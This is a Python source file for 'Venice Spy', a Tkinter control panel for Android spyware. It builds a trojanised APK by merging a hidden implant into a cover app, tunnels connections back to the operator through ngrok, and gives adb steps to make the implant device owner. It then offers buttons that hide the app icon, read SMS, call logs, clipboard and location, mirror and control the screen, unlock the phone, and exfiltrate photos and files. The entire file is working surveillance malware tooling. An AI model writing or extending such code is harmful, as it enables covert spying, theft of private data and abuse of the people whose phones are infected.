#!/usr/bin/env python3
"""Venice Spy panel."""

import base64
import io
import os
import queue
import secrets
import shutil
import socket
import subprocess
import threading
import time
import tkinter as tk
from tkinter import filedialog, messagebox, ttk

import link
import merge

try:
    from PIL import Image, ImageTk
    HAVE_PIL = True
except Exception:
    HAVE_PIL = False

ROOT = os.path.dirname(os.path.abspath(__file__))
BUILDS = os.path.join(ROOT, "Builds")
DUMPS = os.path.join(ROOT, "Dumps")
KEYS = os.path.join(ROOT, "keys")
HOST_REPO = "https://github.com/Younis202/Hikayatna.git"


def lan_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


class App(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("Venice Spy")
        self.geometry("1150x800")
        self.minsize(1000, 700)
        self.q = queue.Queue()
        self.server = None
        self.dev = None
        self.devs = {}
        self.busy = False
        self.streaming = False
        self.orig = (1, 1)
        self.photo = None
        self.drag = None
        self.key = None
        self.pkg = ""
        self._ui()
        self.after(70, self._pump)

    def _ui(self):
        st = ttk.Style(self)
        try:
            st.theme_use("clam")
        except tk.TclError:
            pass
        st.configure("Go.TButton", font=("Segoe UI", 10, "bold"))

        nb = ttk.Notebook(self)
        nb.pack(fill="both", expand=True, padx=8, pady=8)
        self.nb = nb
        self.t_b = ttk.Frame(nb)
        self.t_d = ttk.Frame(nb)
        self.t_s = ttk.Frame(nb)
        self.t_f = ttk.Frame(nb)
        self.t_l = ttk.Frame(nb)
        nb.add(self.t_b, text="  1. Build  ")
        nb.add(self.t_d, text="  2. Devices  ")
        nb.add(self.t_s, text="  3. Screen  ")
        nb.add(self.t_f, text="  4. Files  ")
        nb.add(self.t_l, text="  Log  ")
        self._tab_build()
        self._tab_dev()
        self._tab_screen()
        self._tab_files()

        self.logbox = tk.Text(self.t_l, bg="#0c1014", fg="#9fe8b0", font=("Consolas", 9))
        self.logbox.pack(fill="both", expand=True, padx=6, pady=6)
        self.status = tk.StringVar(value="Ready")
        ttk.Label(self, textvariable=self.status, anchor="w").pack(fill="x", padx=10, pady=3)

    def _tab_build(self):
        f = self.t_b
        box = ttk.LabelFrame(f, text="Cover app to merge into")
        box.pack(fill="x", padx=10, pady=10)
        self.repo = tk.StringVar(value=HOST_REPO)
        self.port = tk.StringVar(value="8443")
        self.name = tk.StringVar(value="album")
        self.ngrok = tk.BooleanVar(value=True)
        self.token = tk.StringVar()

        ttk.Label(box, text="Repository").grid(row=0, column=0, sticky="w", padx=6, pady=5)
        ttk.Entry(box, textvariable=self.repo, width=62).grid(row=0, column=1, columnspan=3, sticky="w")
        ttk.Label(box, text="Port").grid(row=1, column=0, sticky="w", padx=6)
        ttk.Entry(box, textvariable=self.port, width=8).grid(row=1, column=1, sticky="w")
        ttk.Label(box, text="APK name").grid(row=1, column=2, sticky="e", padx=6)
        ttk.Entry(box, textvariable=self.name, width=18).grid(row=1, column=3, sticky="w")
        ttk.Checkbutton(box, text="Public tunnel (phone can be on mobile data)",
                        variable=self.ngrok).grid(row=2, column=0, columnspan=2, sticky="w", padx=6, pady=4)
        ttk.Label(box, text="ngrok token").grid(row=3, column=0, sticky="w", padx=6)
        ttk.Entry(box, textvariable=self.token, width=52, show="*").grid(row=3, column=1, columnspan=3, sticky="w")

        ttk.Button(f, text="BUILD THE APP", style="Go.TButton", command=self._build).pack(pady=10)
        self.done = ttk.Label(f, text="", foreground="#0a7", wraplength=1000, justify="left")
        self.done.pack(anchor="w", padx=12)

        adb = ttk.LabelFrame(f, text="After installing on the phone - run these in a terminal")
        adb.pack(fill="x", padx=10, pady=12)
        self.adb = tk.Text(adb, height=5, bg="#0c1014", fg="#8ecae6", font=("Consolas", 9))
        self.adb.pack(fill="x", padx=6, pady=6)
        self.adb.insert("1.0", "adb pair <ip:port from the phone>\n"
                              "adb connect <ip:port from the phone>\n"
                              "adb shell dpm set-device-owner <package>/com.spy.Owner")
        ttk.Button(adb, text="Copy", command=self._copy_adb).pack(anchor="w", padx=6, pady=4)

    def _tab_dev(self):
        top = ttk.Frame(self.t_d)
        top.pack(fill="x", padx=10, pady=8)
        ttk.Label(top, text="Phone").pack(side="left")
        self.pick = tk.StringVar()
        self.box = ttk.Combobox(top, textvariable=self.pick, width=46, state="readonly")
        self.box.pack(side="left", padx=6)
        self.box.bind("<<ComboboxSelected>>", self._select)

        body = ttk.Frame(self.t_d)
        body.pack(fill="both", expand=True, padx=10)
        left = ttk.Frame(body)
        left.pack(side="left", fill="y")
        right = ttk.Frame(body)
        right.pack(side="left", fill="both", expand=True, padx=10)

        for title, items in [
            ("Setup", [("Grant everything", "@grant"), ("Hide icon", "@hide"),
                       ("Show icon", "@show"), ("Dump outbox", "@outbox")]),
            ("Data", [("Device info", "info"), ("SMS inbox", "sms inbox"),
                      ("SMS sent", "sms sent"), ("Call logs", "calls"),
                      ("Clipboard", "clip"), ("Location", "loc"), ("IP", "ip")]),
            ("Control", [("Unlock", "@unlock"), ("Screen on", "@key 224"),
                         ("Lock", "@key 26"), ("Back", "@key 4"), ("Home", "@key 3")]),
        ]:
            g = ttk.LabelFrame(left, text=title)
            g.pack(fill="x", pady=4)
            for label, cmd in items:
                ttk.Button(g, text=label, width=22,
                           command=lambda c=cmd: self._act(c)).pack(fill="x", padx=4, pady=2)

        self.out = tk.Text(right, bg="#0c1014", fg="#d7e3ee", font=("Consolas", 9))
        self.out.pack(fill="both", expand=True)

    def _tab_screen(self):
        left = ttk.Frame(self.t_s)
        left.pack(side="left", fill="both", expand=True, padx=8, pady=8)
        self.canvas = tk.Canvas(left, width=340, height=640, bg="#000", highlightthickness=1,
                                highlightbackground="#333")
        self.canvas.pack()
        self.cv = self.canvas.create_image(0, 0, anchor="nw")
        self.canvas.bind("<Button-1>", self._press)
        self.canvas.bind("<ButtonRelease-1>", self._release)

        right = ttk.Frame(self.t_s)
        right.pack(side="left", fill="y", padx=8, pady=8)
        ttk.Button(right, text="Enable mirroring", command=lambda: self._act("@mirror")).pack(fill="x", pady=2)
        self.sbtn = ttk.Button(right, text="START", style="Go.TButton", command=self._toggle)
        self.sbtn.pack(fill="x", pady=4)
        for label, code in (("Back", 4), ("Home", 3), ("Recents", 187), ("Power", 26)):
            ttk.Button(right, text=label, command=lambda c=code: self._act("@key %d" % c)).pack(fill="x", pady=1)
        self.txt = tk.StringVar()
        e = ttk.Entry(right, textvariable=self.txt, width=24)
        e.pack(fill="x", pady=(10, 2))
        e.bind("<Return>", lambda _e: self._send_text())
        ttk.Button(right, text="Send text", command=self._send_text).pack(fill="x")

    def _tab_files(self):
        box = ttk.LabelFrame(self.t_f, text="Phone path")
        box.pack(fill="x", padx=10, pady=10)
        self.remote = tk.StringVar(value="/sdcard/DCIM/Camera/")
        ttk.Entry(box, textvariable=self.remote, width=70).grid(row=0, column=0, padx=6, pady=6)
        ttk.Button(box, text="List", command=lambda: self._act("@ls")).grid(row=0, column=1, padx=4)
        ttk.Button(box, text="Download", command=lambda: self._act("@dl")).grid(row=0, column=2, padx=4)
        ttk.Button(self.t_f, text="Upload a file to the phone", command=self._up).pack(pady=4)
        self.fout = tk.Text(self.t_f, bg="#0c1014", fg="#d7e3ee", font=("Consolas", 9))
        self.fout.pack(fill="both", expand=True, padx=10, pady=8)

    def _log(self, m):
        self.q.put(("log", m))

    def _pump(self):
        try:
            while True:
                k, v = self.q.get_nowait()
                if k == "log":
                    self.logbox.insert("end", "[%s] %s\n" % (time.strftime("%H:%M:%S"), v))
                    self.logbox.see("end")
                    self.status.set(str(v)[:100])
                elif k == "dev":
                    self._add(v)
                elif k == "frame":
                    self._show_frame(v)
                elif k == "built":
                    self.done.config(text="APK: " + v)
                elif k == "text":
                    self.out.insert("end", v + "\n")
                    self.out.see("end")
                elif k == "files":
                    self.fout.insert("end", v + "\n")
        except queue.Empty:
            pass
        self.after(70, self._pump)

    def _copy_adb(self):
        self.clipboard_clear()
        self.clipboard_append(self.adb.get("1.0", "end").strip())
        self.status.set("adb commands copied")

    def _build(self):
        if self.busy:
            return
        self.busy = True
        self.nb.select(self.t_l)
        threading.Thread(target=self._work, daemon=True).start()

    def _work(self):
        try:
            host, port = lan_ip(), int(self.port.get())
            if self.ngrok.get():
                from pyngrok import conf, ngrok
                if self.token.get().strip():
                    conf.get_default().auth_token = self.token.get().strip()
                tun = ngrok.connect(port, "tcp")
                host, port = tun.public_url.replace("tcp://", "").split(":")
                port = int(port)
                self._log("tunnel " + host + ":" + str(port))
            self.key = secrets.token_bytes(32)
            os.makedirs(KEYS, exist_ok=True)
            with open(os.path.join(KEYS, "session.key"), "wb") as fh:
                fh.write(self.key)
            self._listen(port)
            out = os.path.join(BUILDS, (self.name.get().strip() or "album") + ".apk")
            self._log("merging and building, several minutes...")
            path, pkg, label, _k = merge.make(self.repo.get().strip(), host, port, out,
                                              base64.b64encode(self.key).decode())
            self.pkg = pkg
            lines = ("adb pair <ip:port>\nadb connect <ip:port>\n"
                     "adb shell dpm set-device-owner %s/com.spy.Owner" % pkg)
            self.adb.delete("1.0", "end")
            self.adb.insert("1.0", lines)
            self._log("done: " + path)
            self.q.put(("built", path))
        except Exception as e:
            self._log("FAILED: " + str(e))
        finally:
            self.busy = False

    def _listen(self, port):
        if self.server:
            return
        self.server = link.Server(lambda d: self.q.put(("dev", d)), self.key)
        self.server.start(port)
        self._log("listening on " + str(port))

    def _add(self, dev):
        key = "%s:%s" % dev.addr[:2]
        self.devs[key] = dev
        self.box["values"] = list(self.devs)
        self.pick.set(key)
        self._select()
        self._log("phone online: " + key + " " + dev.banner)

    def _select(self, _e=None):
        self.dev = self.devs.get(self.pick.get())

    def _need(self):
        if not self.dev or not self.dev.alive:
            messagebox.showinfo("No phone", "Wait for a phone, or build and install first.")
            return False
        return True

    def _act(self, cmd):
        if cmd == "@ls":
            return self._run(lambda: self.q.put(("files", self.dev.cmd("info"))))
        if cmd == "@dl":
            return self._run(lambda: self._log("saved " + self.dev.pull(self.remote.get(), DUMPS)))
        if not self._need():
            return
        self._run(lambda: self._exec(cmd))

    def _exec(self, cmd):
        d = self.dev
        if cmd == "@grant":
            self.q.put(("text", d.grant()))
        elif cmd == "@hide":
            self.q.put(("text", d.hide(True)))
        elif cmd == "@show":
            self.q.put(("text", d.hide(False)))
        elif cmd == "@outbox":
            self.q.put(("text", d.outbox()))
        elif cmd == "@unlock":
            d.key(224); time.sleep(0.4); d.key(82); self.q.put(("text", "unlocked"))
        elif cmd == "@mirror":
            self.q.put(("text", d.screen_start()))
        elif cmd.startswith("@key "):
            self.q.put(("text", d.key(int(cmd.split()[1]))))
        elif cmd == "loc":
            self.q.put(("text", d.loc()))
        elif cmd.startswith("sms "):
            self.q.put(("text", d.sms(cmd.split()[1])))
        else:
            self.q.put(("text", getattr(d, cmd)() if hasattr(d, cmd) else d.cmd(cmd)))

    def _run(self, fn):
        if not self._need():
            return
        threading.Thread(target=fn, daemon=True).start()

    def _toggle(self):
        if self.streaming:
            self.streaming = False
            self.sbtn.config(text="START")
            return
        if not self._need():
            return
        self.streaming = True
        self.sbtn.config(text="STOP")
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        while self.streaming and self.dev:
            f = self.dev.frame(4.0)
            if f:
                self.q.put(("frame", f))
            n = self.dev.note()
            if n:
                self._log("event: " + n)

    def _show_frame(self, data):
        if not HAVE_PIL:
            return
        try:
            img = Image.open(io.BytesIO(data)).convert("RGB")
        except Exception:
            return
        self.orig = img.size
        img.thumbnail((340, 640))
        self.photo = ImageTk.PhotoImage(img)
        self.canvas.itemconfig(self.cv, image=self.photo)

    def _press(self, e):
        self.drag = (e.x, e.y)

    def _release(self, e):
        if not self._need() or not self.drag:
            return
        w = self.canvas.winfo_width() or 1
        h = self.canvas.winfo_height() or 1
        x1 = int(self.drag[0] / w * self.orig[0])
        y1 = int(self.drag[1] / h * self.orig[1])
        x2 = int(e.x / w * self.orig[0])
        y2 = int(e.y / h * self.orig[1])
        far = abs(e.x - self.drag[0]) + abs(e.y - self.drag[1]) > 14
        self.drag = None
        if far:
            threading.Thread(target=self.dev.swipe, args=(x1, y1, x2, y2), daemon=True).start()
        else:
            threading.Thread(target=self.dev.tap, args=(x2, y2), daemon=True).start()

    def _send_text(self):
        if not self._need() or not self.txt.get():
            return
        v = self.txt.get()
        self.txt.set("")
        threading.Thread(target=self.dev.text, args=(v,), daemon=True).start()

    def _up(self):
        if not self._need():
            return
        p = filedialog.askopenfilename()
        if not p:
            return
        self._run(lambda: self._log("uploaded " + self.dev.push(p, os.path.basename(p))))


if __name__ == "__main__":
    App().mainloop()